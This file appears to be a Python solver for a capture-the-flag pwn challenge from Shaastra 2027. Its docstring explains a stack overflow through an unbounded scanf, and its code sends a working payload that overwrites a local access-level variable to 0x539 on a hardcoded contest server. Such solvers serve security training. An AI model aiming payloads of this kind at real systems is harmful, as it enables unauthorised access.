#!/usr/bin/env python3
"""ERROR 404! (pwn) solver - Shaastra 2027 Round 2.

Vuln (from disassembly of vuln @ 0x40120a):
  - char buf[?] at rbp-0x50, read with scanf("%s", &buf)  (no bounds check)
  - int access_level at rbp-0x4, initialized to 0
  - if (access_level == 0x539) { fopen("flag.txt","r"); fgets; printf flag; }
    else puts("Error 404 !")

Offset: rbp-0x50 (buf) to rbp-0x4 (access_level) = 0x4c = 76 bytes.
Payload: b"A"*76 + p32(0x539)  (overwrites access_level with 1337)

Service: nc 34.14.161.157 5001
"""

import socket
import struct
import sys

HOST, PORT = "34.14.161.157", 5001


def recv_all(s, timeout=2):
    import time
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
            time.sleep(0.1)
            s.settimeout(0.3)
    except Exception:
        pass
    return data


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else HOST
    port = int(sys.argv[2]) if len(sys.argv) > 2 else PORT
    s = socket.create_connection((host, port), timeout=10)
    banner = recv_all(s)
    print(banner.decode(errors="replace"), end="")

    payload = b"A" * 76 + struct.pack("<I", 0x539)  # overwrite access_level -> 1337
    s.sendall(payload + b"\n")

    import time
    time.sleep(0.5)
    resp = recv_all(s, timeout=3)
    print(resp.decode(errors="replace"))
    s.close()


if __name__ == "__main__":
    main()
